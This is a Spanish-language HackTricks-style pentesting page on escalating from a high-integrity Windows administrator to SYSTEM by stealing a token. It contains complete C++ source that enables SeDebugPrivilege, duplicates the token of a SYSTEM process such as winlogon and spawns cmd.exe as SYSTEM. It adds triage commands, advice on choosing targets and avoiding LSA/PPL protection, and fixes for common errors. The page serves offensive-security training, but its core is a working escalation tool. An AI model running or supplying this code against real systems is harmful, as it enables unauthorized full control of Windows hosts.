# <span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>De SeImpersonate a System

{{#include ../../banners/hacktricks-training.md}}

Esta página trata sobre la versión **manual** para pasar de un **proceso de administrador de alta integridad** a **`NT AUTHORITY\SYSTEM`** mediante **la apertura de un proceso SYSTEM no protegido, la duplicación de su token y la creación de un proceso hijo con ese token**.

Si solo tienes **`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`** , pero **no puedes abrir un proceso SYSTEM adecuado**, la vía de **Potato / canalización con nombre** suele ser más fiable:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

Si lo que quieres no es solo `SYSTEM`, sino un **token SYSTEM con tantos privilegios como sea posible**, consulta también:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Evaluación rápida

Antes de intentar robar un token, valida rápidamente el contexto:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

Notas prácticas:

- Un token de administrador de **alta integridad** suele bastar para **habilitar `SeDebugPrivilege`** y abrir muchos procesos SYSTEM no protegidos.
- **`CreateProcessWithTokenW` requiere `SeImpersonatePrivilege`** en el proceso que realiza la llamada. Si esa API falla con `1314`, usa `CreateProcessAsUserW` después de haber duplicado un token principal SYSTEM.
- En las versiones modernas de Windows, **`lsass.exe` suele ser un objetivo poco conveniente** , porque **la protección de LSA / PPL** bloquea el acceso incluso para administradores con `SeDebugPrivilege`. Es preferible usar **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** o una instancia temprana de **`svchost.exe`** que se ejecute como SYSTEM.
- No todos los procesos SYSTEM tienen un token igual de útil. Si obtienes SYSTEM, pero observas que faltan privilegios, prueba con otro proceso SYSTEM en lugar de asumir que la técnica no funciona.

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>Elige cuidadosamente el PID

La forma más sencilla de conseguir que esto funcione de manera fiable es **elegir un proceso SYSTEM cuya DACL permita realmente a los administradores consultar el proceso y duplicar su token**.

Buenos candidatos para probar primero:

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- algunas instancias tempranas de `svchost.exe` que se ejecutan como SYSTEM

Evita por defecto:

- `lsass.exe` en equipos donde esté habilitado **RunAsPPL / la protección de LSA**
- procesos protegidos o sensibles desde el punto de vista de la seguridad que devuelven `Access denied` incluso después de habilitar `SeDebugPrivilege`

Puedes inspeccionar los procesos candidatos y sus tokens/ACL con **Process Explorer** o **Process Hacker** ejecutados con privilegios elevados.

### <span class="translation-source-anchor" id="code"></span>Código

El siguiente código procede de [este artículo sobre tokens de acceso](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962). Acepta un **identificador de proceso como argumento** e inicia un shell de comandos **como el usuario** de ese proceso.<sup>[[3]](#references)</sup>\
Desde un proceso de alta integridad, puedes **indicar el PID de un proceso que se ejecute como System** (como `winlogon`, `wininit`) y ejecutar un `cmd.exe` como SYSTEM.<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="useful-api--access-right-notes"></span>Notas útiles sobre API y derechos de acceso

El ejemplo usa `MAXIMUM_ALLOWED`, pero para las operaciones reales conviene recordar los requisitos mínimos:

- `OpenProcessToken()` solo requiere que el **identificador del proceso** se haya abierto con **`PROCESS_QUERY_LIMITED_INFORMATION`**.
- Para usar `CreateProcessWithTokenW()`, el **identificador del token principal** debe tener **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.<sup>[[1]](#references)</sup>
- `DuplicateTokenEx()` debe crear un **token principal** (`TokenPrimary`), no solo un token de suplantación.
- Si ya te has suplantado como SYSTEM y `CreateProcessWithTokenW()` sigue fallando con `1314`, prueba con `CreateProcessAsUserW()`.

Eso significa que **normalmente no hace falta abrir el proceso de destino con `PROCESS_ALL_ACCESS`, y resulta más intrusivo** que solicitar únicamente los derechos necesarios para consultar el token.

## Error

En ocasiones, puede que intentes suplantar a System y no funcione, y que aparezca un resultado como el siguiente:

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

Esto significa que, aunque se esté ejecutando con un nivel de integridad alto, **no se tienen permisos suficientes** sobre ese proceso/token de destino.\
Veamos los permisos actuales del Administrador sobre los procesos `svchost.exe` con **Process Explorer** (también puedes usar **Process Hacker**):

1. Selecciona un proceso `svchost.exe`
2. Haz clic con el botón derecho --> Propiedades
3. En la pestaña «Seguridad», haz clic en el botón «Permisos» de la esquina inferior derecha
4. Haz clic en «Avanzado»
5. Selecciona «Administradores» y haz clic en «Editar»
6. Haz clic en «Mostrar permisos avanzados»

![Código - Error: 6. Haz clic en «Mostrar permisos avanzados»](<../../images/image (437).png>)

La imagen anterior contiene todos los privilegios que tiene «Administradores» sobre el proceso seleccionado (como puedes ver, en el caso de `svchost.exe`, solo tienen privilegios de «Consulta»)

Consulta los privilegios que tiene «Administradores» sobre `winlogon.exe`:

![Código - Error: Consulta los privilegios que tiene «Administradores» sobre winlogon.exe](<../../images/image (1102).png>)

En ese proceso, «Administradores» pueden «Leer memoria» y «Leer permisos», lo que probablemente les permite suplantar el token que usa este proceso.

### <span class="translation-source-anchor" id="common-failure-causes"></span>Causas habituales de errores

- **`OpenProcess()` / `OpenProcessToken()` -> `5 (Access denied)`**: la DACL del proceso te bloquea o el destino está **protegido/PPL**. Elige otro proceso SYSTEM.
- **`DuplicateTokenEx()` -> `5 (Access denied)`**: el identificador de tu token se abrió sin derechos suficientes o la DACL del token de destino impide la duplicación.
- **`CreateProcessWithTokenW()` -> `1314`**: quien realiza la llamada no tiene **`SeImpersonatePrivilege`** habilitado actualmente. Intenta habilitarlo primero o usa `CreateProcessAsUserW()` con el token principal duplicado.
- **`CreateProcessWithTokenW()` -> `1326`** tras fallos anteriores: esto suele significar simplemente que falló el paso previo de duplicación o suplantación del token, por lo que no hay ningún token principal utilizable para iniciar el proceso secundario.

## <span class="translation-source-anchor" id="operator-notes"></span>Notas para operadores

- Esta técnica es excelente cuando ya tienes **permisos de administrador local y nivel de integridad alto** y solo quieres una forma rápida y manual de obtener SYSTEM sin poner en marcha un servicio ni una cadena de coerción mediante una canalización con nombre.
- En entornos reforzados de Windows 11 / Server, **la protección de LSA es cada vez más común**, así que un flujo de trabajo que presupone que `lsass.exe` siempre se puede leer es poco fiable. **`winlogon.exe` / `wininit.exe` / `services.exe` suelen ser mejores opciones iniciales**.<sup>[[2]](#references)</sup>
- Si acabas en el contexto de una **cuenta de servicio** en lugar de un escritorio de administrador con privilegios elevados, la **familia Potato** suele ser más adecuada que esta página.



## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Microsoft: CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost: Abusar de los tokens de Windows para comprometer Active Directory sin tocar LSASS](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [Comprender y abusar de los tokens de proceso — Parte II](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
